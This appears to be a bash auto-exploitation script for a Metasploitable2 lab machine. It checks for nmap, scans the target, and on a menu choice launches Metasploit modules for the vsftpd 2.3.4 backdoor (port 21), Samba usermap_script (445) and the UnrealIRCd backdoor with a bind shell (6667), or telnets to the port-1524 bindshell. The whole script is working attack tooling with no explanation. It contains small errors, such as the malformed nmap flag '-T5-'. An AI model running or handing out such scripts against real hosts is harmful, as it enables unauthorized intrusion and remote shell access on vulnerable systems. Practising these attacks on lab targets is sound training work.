#!/bin/bash

# checking tools
setupTool(){
	local setup=("nmap" "john")
	local code=0

	for p in "${setup[@]}";do
  		if ! command -v "$p" >/dev/null 2>&1; then
    			echo "ERROR: $p not found. Install : sudo apt install $p"
    			code=1
  		fi
	done

	if [ "$code" -eq 1 ]; then
  		echo "Please install these tools before"
		exit 3
	else
		echo "Tools are already set. Let exploit!!"
		echo "

░░░░░░░░░░░░░░░░░░░░░░█████████
░░███████░░░░░░░░░░███▒▒▒▒▒▒▒▒███
░░█▒▒▒▒▒▒█░░░░░░░███▒▒▒▒▒▒▒▒▒▒▒▒▒███
░░░█▒▒▒▒▒▒█░░░░██▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░░░░█▒▒▒▒▒█░░░██▒▒▒▒▒██▒▒▒▒▒▒██▒▒▒▒▒███
░░░░░█▒▒▒█░░░█▒▒▒▒▒▒████▒▒▒▒████▒▒▒▒▒▒██
░░░█████████████▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░░░█▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒▒▒▒▒▒██
░██▒▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒██▒▒▒▒▒▒▒▒▒▒██▒▒▒▒██
██▒▒▒███████████▒▒▒▒▒██▒▒▒▒▒▒▒▒██▒▒▒▒▒██
█▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒████████▒▒▒▒▒▒▒██
██▒▒▒▒▒▒▒▒▒▒▒▒▒▒█▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░█▒▒▒███████████▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒██
░██▒▒▒▒▒▒▒▒▒▒████▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒▒█
░░████████████░░░█████████████████

"
	fi
}
#Port scanning
portScan(){
	local IP="$1"
	if [[ -f "./nmap-list.txt"  ]]  ; then
        	read -p "You had done an nmap scan. Do you want to scan this network again? (y/n) : " $REPLY
        	if [[ $REPLY == "y" || $REPLY == "Y" ]];then
                	#nmap result to file
			sudo nmap -sS -T5- "$IP" -o "nmap-list.txt" 1>/dev/null
        	else
			echo "Use the orignal file."
		fi
	else #have no nmap-list.txt
		sudo nmap -sS -T5- "$IP" -o "nmap-list.txt" 1>/dev/null

	fi
}

#Exploit Port
exploit(){
	local portNumber="$1"
	local IP="$2"
	echo "Exploiting Port : $portNumber / IP : $IP. Please wait a minute."
	echo "⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢀⡀⠀⠀⠀⠀
⠀⠀⠀⠀⢀⡴⣆⠀⠀⠀⠀⠀⣠⡀⠀⠀⠀⠀⠀⠀⣼⣿⡗⠀⠀⠀⠀
⠀⠀⠀⣠⠟⠀⠘⠷⠶⠶⠶⠾⠉⢳⡄⠀⠀⠀⠀⠀⣧⣿⠀⠀⠀⠀⠀
⠀⠀⣰⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢻⣤⣤⣤⣤⣤⣿⢿⣄⠀⠀⠀⠀
⠀⠀⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣧⠀⠀⠀⠀⠀⠀⠙⣷⡴⠶⣦
⠀⠀⢱⡀⠀⠉⠉⠀⠀⠀⠀⠛⠃⠀⢠⡟⠀⠀⠀⢀⣀⣠⣤⠿⠞⠛⠋
⣠⠾⠋⠙⣶⣤⣤⣤⣤⣤⣀⣠⣤⣾⣿⠴⠶⠚⠋⠉⠁⠀⠀⠀⠀⠀⠀
⠛⠒⠛⠉⠉⠀⠀⠀⣴⠟⢃⡴⠛⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠛⠛⠋⠁"
	if [[ $portNumber  -eq 21 ]];then
		msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS $2; exploit; exit;"
		#searchsploit ftp backdoor |grep ".*\.py$"|tr -s ' '|cut -d ' ' -f8 | xargs searchsploit -m
		#python2 49757.py "$IP"
	elif [[ $portNumber -eq 445 ]];then
		msfconsole -q -x "use exploit/multi/samba/usermap_script ; set RHOSTS $2; exploit; exit;"

	elif [[ $portNumber -eq 6667 ]];then
		msfconsole -q -x "use exploit/unix/irc/unreal_ircd_3281_backdoor ; set RHOSTS $2;set payload payload/cmd/unix/bind_perl ;exploit; exit;"

	elif [[ $portNumber -eq  1524 ]];then
		#msfconsole -q -x "use ; set RHOSTS $2; exploit; exit;"
		telnet $IP 1524
	else
		echo "Wrong port number"
		exit 4
	fi

}
# Main
setupTool

read -p "Input your target ip (metaspoilable2 : 192.168.132.129): " ip_target
IP="${ip_target:-192.168.132.129}"
if ping -c 1 -W 1 "$IP" > /dev/null;then
	echo "Target is alive" 
	portScan "$IP"
	echo
else
	echo "Not Alive"
	exit 1
fi


echo "Nmap result:"
ports=(21 445 6667 1524)
file="nmap-list.txt"
for i in "${!ports[@]}"; do
  	p=${ports[$i]}
	if grep -E -q "^${p}/tcp[[:space:]]+open" "$file" 2>/dev/null; then
    		result=$(grep -E "^${p}/tcp[[:space:]]+open" "$file" | head -n1)
		echo "$result is open"
 	 fi
done
echo "-----------------------"

PS3="Select port to exploit: "
select choice in "${ports[@]}" "Quit"; do
  case "$choice" in
    21)   exploit 21 $IP ;break;;
    445)   exploit 445 $IP ;break ;;
    6667) exploit 6667 $IP ; break ;;
    1524) exploit 1524 $IP ; break ;;
    "Quit") echo "Exit"; break ;;
    *)    echo "Select wrong choice: $REPLY";;  
  esac
done

exit 0


